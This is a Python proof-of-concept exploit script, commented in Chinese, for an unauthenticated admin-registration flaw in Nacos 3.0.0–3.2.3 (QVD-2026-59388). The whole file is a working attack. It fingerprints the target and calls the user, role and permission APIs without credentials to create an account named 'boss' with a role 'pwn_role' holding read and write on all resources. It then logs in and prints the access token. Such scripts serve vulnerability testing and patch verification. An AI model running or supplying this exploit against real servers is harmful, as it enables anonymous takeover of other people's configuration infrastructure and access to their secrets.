#!/usr/bin/env python3
# PoC: Nacos QVD-2026-59388 未授权管理员注册
# 适用: 3.0.0 <= Nacos <= 3.2.3
#
# 原理: UserControllerV3/RoleControllerV3/PermissionControllerV3 的 @Secured
#       缺 apiType -> 默认 OPEN_API -> AuthFilter(open api 鉴权默认关) -> 完全无鉴权
#       三步无鉴权调用即可注册一个拥有完整管理权限的用户:
#         1) createUser       创建任意名字用户
#         2) createRole       创建角色并绑定该用户
#         3) createPermission 给角色授权全资源读写 (namespace:group:dataId = *:*:*)
#       结果: 得到一个非 ROLE_ADMIN 但具备管理员操作权限的账号
#       (无需任何已有凭据, 匿名即可完成)

import urllib.request, urllib.parse, json, sys, ssl

def usage():
    print("用法: python nacos_admin_reg.py <目标> [用户名] [密码]")
    print("  目标: http://IP:8848/nacos  (server API, 含 context path)")
    print("  用户名/密码: 可选, 默认 boss / Admin@123")
    sys.exit(1)

if len(sys.argv) < 2:
    usage()

B = sys.argv[1].rstrip("/")
USER = sys.argv[2] if len(sys.argv) > 2 else "boss"
PASS = sys.argv[3] if len(sys.argv) > 3 else "Admin@123"
ROLE = "pwn_role"

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE
opener = urllib.request.build_opener(urllib.request.HTTPSHandler(context=ctx))

def req(method, path, data=None):
    body = urllib.parse.urlencode(data).encode() if data else None
    h = {'User-Agent': 'Mozilla/5.0'}
    if body:
        h['Content-Type'] = 'application/x-www-form-urlencoded'
    r = urllib.request.Request(B + path, data=body, headers=h, method=method)
    try:
        resp = opener.open(r, timeout=15)
        raw = resp.read().decode('utf-8', 'ignore')
    except urllib.error.HTTPError as e:
        raw = e.read().decode('utf-8', 'ignore')
        try:
            return e.code, json.loads(raw)
        except Exception:
            return e.code, raw
    except Exception as e:
        return -1, str(e)
    try:
        return resp.status, json.loads(raw)
    except Exception:
        return resp.status, raw

def check_nacos():
    """前置检测: 确认目标是否为 Nacos 3.x 且漏洞面可达"""
    print("[0] 前置检测: 确认目标是否为 Nacos...")
    # a) 根路径特征 (Nacos 3.x 返回纯文本提示)
    st, body = req("GET", "/")
    sig = body if isinstance(body, str) else json.dumps(body, ensure_ascii=False)
    print(f"    GET / -> {st} {sig[:100]}")
    nacos_sig = any(k in sig for k in ["Nacos", "nacos", "console"])
    if st == 200 and nacos_sig:
        print("    [+] 根路径存在 Nacos 特征")
    else:
        print("    [~] 根路径无 Nacos 特征, 继续探测 API")

    # b) 未授权用户列表 (Nacos 3.x auth-plugin 特征 + 漏洞面)
    st, j = req("GET", "/v3/auth/user/list?pageNo=1&pageSize=9&search=accurate")
    if st == 200 and isinstance(j, dict) and j.get("code") == 0:
        print("    [+] 未授权访问 /v3/auth/user/list 成功 = Nacos 3.x (3.0.0-3.2.3) 漏洞面存在")
        total = j.get("data", {}).get("totalCount", 0)
        print(f"    [+] 现有用户数: {total}")
        return True
    else:
        print(f"    [-] /v3/auth/user/list 未授权不可达 ({st} {str(j)[:80]})")
        print("    [-] 可能已修复(>=3.2.4)或非受影响版本, 终止")
        return False

def main():
    print(f"[*] 目标: {B}")
    print(f"[*] 注册管理员: {USER} / {PASS}")
    print()

    if not check_nacos():
        print()
        print("=== [-] 目标非受影响 Nacos, 未执行注册 ===")
        return

    # 1) 创建用户
    print("[1] POST /v3/auth/user 创建用户...")
    st, j = req("POST", "/v3/auth/user", {"username": USER, "password": PASS})
    if st == 200 and j.get("code") == 0:
        print(f"    [+] 用户创建成功: {USER}")
    elif st == 200 and "already exist" in str(j.get("message", "")):
        print(f"    [=] 用户已存在, 继续")
    else:
        print(f"    [-] 失败: {j}")
        return

    # 2) 创建角色并绑定
    print("[2] POST /v3/auth/role 创建角色并绑定...")
    st, j = req("POST", "/v3/auth/role", {"role": ROLE, "username": USER})
    if st == 200 and j.get("code") == 0:
        print(f"    [+] 角色 {ROLE} -> {USER} 绑定成功")
    else:
        print(f"    [-] 失败: {j}")
        return

    # 3) 授权全资源读写
    print("[3] POST /v3/auth/permission 授权全资源读写 (*:*:*)...")
    ok = True
    for act in ["r", "w"]:
        st, j = req("POST", "/v3/auth/permission",
                    {"role": ROLE, "resource": "*:*:*", "action": act})
        if st == 200 and j.get("code") == 0:
            print(f"    [+] 授权 {act} 成功")
        else:
            print(f"    [-] 授权 {act} 失败: {j}")
            ok = False
    if not ok:
        return

    # 4) 登录验证 (带重试: 新建用户权限缓存有 ~15s 时序)
    import time
    print("[4] POST /v3/auth/user/login 验证登录...")
    st, j = 0, {}
    for i in range(5):
        st, j = req("POST", "/v3/auth/user/login", {"username": USER, "password": PASS})
        if st == 200 and j.get("accessToken"):
            break
        time.sleep(3)
    if st == 200 and j.get("accessToken"):
        print(f"    [+] 登录成功")
        print(f"    [+] token: {j['accessToken'][:40]}...")
        print(f"    [+] globalAdmin: {j.get('globalAdmin')}")
        print(f"    [+] username: {j.get('username')}")
    else:
        print(f"    [-] 登录失败: {j}")
        return

    print()
    print("=== [!!!] VULNERABLE: Nacos QVD-2026-59388 未授权管理员注册成功 ===")
    print(f"=== 账号: {USER} / {PASS} (具备完整管理权限) ===")

if __name__ == "__main__":
    main()
